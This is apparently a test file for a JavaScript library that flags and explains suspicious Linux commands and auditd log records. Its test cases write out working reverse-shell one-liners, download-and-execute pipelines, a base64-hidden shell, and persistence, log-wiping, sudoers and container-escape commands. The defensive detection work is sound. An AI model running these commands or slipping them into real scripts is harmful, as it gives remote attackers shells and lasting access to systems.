import assert from "node:assert/strict";
import { test } from "node:test";

import { decodeBase64Text, explainLinux, explainLinuxLine, explainSegment, parseAuditd, splitSegments } from "../assets/js/lib/linuxcmd.js";

const hex = (s) => Buffer.from(s).toString("hex").toUpperCase();
const titles = (l) => l.findings.map((f) => f.title);

test("linuxcmd: reverse shells", () => {
  const cases = [
    ["bash -i >& /dev/tcp/203.0.113.50/4444 0>&1", "Interactive reverse shell over /dev/tcp"],
    ["nc 198.51.100.12 9001 -e /bin/sh", "netcat runs a shell for a remote host"],
    ["rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 198.51.100.12 9001 > /tmp/f", "Named-pipe reverse shell"],
    [`python3 -c 'import socket,os;s=socket.socket();s.connect(("203.0.113.50",443));os.dup2(s.fileno(),0)'`, "Python reverse shell"],
    ["socat exec:'bash -li',pty tcp:203.0.113.50:8443", "socat executes a program over the network"],
    ["awk 'BEGIN{s=\"/inet/tcp/0/203.0.113.50/4444\"}'", "awk reverse shell"],
  ];
  for (const [cmd, title] of cases) assert.ok(titles(explainLinuxLine(cmd)).includes(title), `${title} for: ${cmd}`);
  const f = explainLinuxLine(cases[0][0]).findings.find((x) => x.title === cases[0][1]);
  assert.equal(f.attack, "T1059.004");
  assert.equal(f.severity, "high");
  assert.ok(!titles(explainLinuxLine(cases[0][0])).includes("Raw socket through /dev/tcp"), "fallback rule suppressed");
});

test("linuxcmd: download-and-execute and IOCs", () => {
  const l = explainLinuxLine("curl -fsSL http://198.51.100.7/x.sh | sudo bash");
  assert.ok(titles(l).includes("Download piped straight into a shell"));
  assert.ok(l.findings.some((f) => f.title === "URL in command line" && f.match === "http://198.51.100.7/x.sh"));
  assert.ok(!l.findings.some((f) => f.title === "IP address in command line"), "IP inside a URL is not repeated");
  const w = explainLinuxLine("wget -q http://files.example.net/k -O /tmp/.k && chmod +x /tmp/.k");
  assert.ok(titles(w).includes("File downloaded into a temp folder"));
  assert.ok(titles(w).includes("Temp file made executable"));
});

test("linuxcmd: base64 payload is decoded and explained", () => {
  const b64 = Buffer.from("bash -i >& /dev/tcp/203.0.113.50/4444 0>&1").toString("base64");
  const l = explainLinuxLine(`echo ${b64} | base64 -d | bash`);
  assert.ok(titles(l).includes("Base64-decoded payload"));
  assert.equal(l.decoded.length, 1);
  assert.equal(l.decoded[0].text, "bash -i >& /dev/tcp/203.0.113.50/4444 0>&1");
  assert.ok(titles(l).includes("Interactive reverse shell over /dev/tcp (inside Base64)"));
  assert.equal(decodeBase64Text("AAECAwQFBgcICQoLDA0ODw=="), null, "binary is not treated as text");
});

test("linuxcmd: persistence, evasion and privilege rules", () => {
  const r = explainLinux(
    [
      '(crontab -l; echo "*/5 * * * * /tmp/.x/upd") | crontab -',
      'echo "ssh-ed25519 AAAAC3Nza opsuser@build01.example" >> /root/.ssh/authorized_keys',
      "systemctl enable --now kworker-update.service",
      "unset HISTFILE; history -c",
      "rm -f /var/log/auth.log",
      "echo 'x ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers",
      "docker run --privileged -v /:/host -it alpine chroot /host",
      "# a comment line is skipped",
    ].join("\n"),
  );
  assert.equal(r.lines.length, 7);
  const all = r.findings.map((f) => f.attack);
  for (const id of ["T1053.003", "T1098.004", "T1543.002", "T1070.003", "T1070.002", "T1548.003", "T1611"]) assert.ok(all.includes(id), id);
  assert.equal(r.counts.high + r.counts.medium + r.counts.low + r.counts.info, r.findings.length);
});

test("linuxcmd: no false positives on routine commands", () => {
  for (const cmd of ["ls -la /home", 'echo "started" >> /var/log/myapp.log', "tar xzf release.tar.gz", "git pull origin main"]) {
    assert.deepEqual(explainLinuxLine(cmd).findings.filter((f) => f.severity !== "low"), [], cmd);
  }
});

test("linuxcmd: pipeline parts are split and explained", () => {
  const segs = splitSegments(`curl -s "http://a.example/x|y" | sudo bash && echo ok; sleep 1 & echo $(id | cut -d' ' -f1) 2>&1`);
  assert.deepEqual(segs.map((s) => s.op), ["", "|", "&&", ";", "&"]);
  assert.equal(segs[0].text, 'curl -s "http://a.example/x|y"', "pipe inside quotes kept");
  assert.equal(segs[4].text, "echo $(id | cut -d' ' -f1) 2>&1", "pipe inside $( ) and 2>&1 kept");
  const p = explainSegment(segs[1]);
  assert.equal(p.command, "bash");
  assert.equal(p.sudo, true);
  assert.match(p.explain, /shell/i);
  assert.equal(explainSegment({ op: "", text: "FOO=1 nohup /tmp/.kw -c x" }).command, ".kw");
  assert.equal(explainSegment({ op: "", text: "python3.11 -c 'x'" }).command, "python3");
});

test("linuxcmd: auditd EXECVE and PROCTITLE records become commands", () => {
  const cmd = "wget -qO- http://files.example.net/m | sh";
  const log = [
    'type=SYSCALL msg=audit(1797761220.412:9021): arch=c000003e syscall=59 success=yes comm="sh"',
    `type=EXECVE msg=audit(1797761220.412:9021): argc=3 a0="sh" a1="-c" a2=${hex(cmd)}`,
    `type=PROCTITLE msg=audit(1797761220.412:9021): proctitle=${hex(`sh\0-c\0${cmd}`)}`,
    `type=PROCTITLE msg=audit(1797761262.870:9041): proctitle=${hex("cat\0/etc/shadow")}`,
  ].join("\n");
  const recs = parseAuditd(log);
  assert.equal(recs.length, 2, "EXECVE wins over PROCTITLE for the same event");
  assert.equal(recs[0].command, `sh -c '${cmd}'`);
  assert.equal(recs[0].source, "auditd EXECVE");
  assert.equal(recs[0].time, "2026-12-20T10:07:00.412Z");
  assert.equal(recs[1].command, "cat /etc/shadow");
  const r = explainLinux(log);
  assert.equal(r.lines.length, 2, "SYSCALL line is skipped");
  assert.ok(titles(r.lines[0]).includes("Download piped straight into a shell"));
  assert.ok(titles(r.lines[1]).includes("Password hashes accessed"));
});
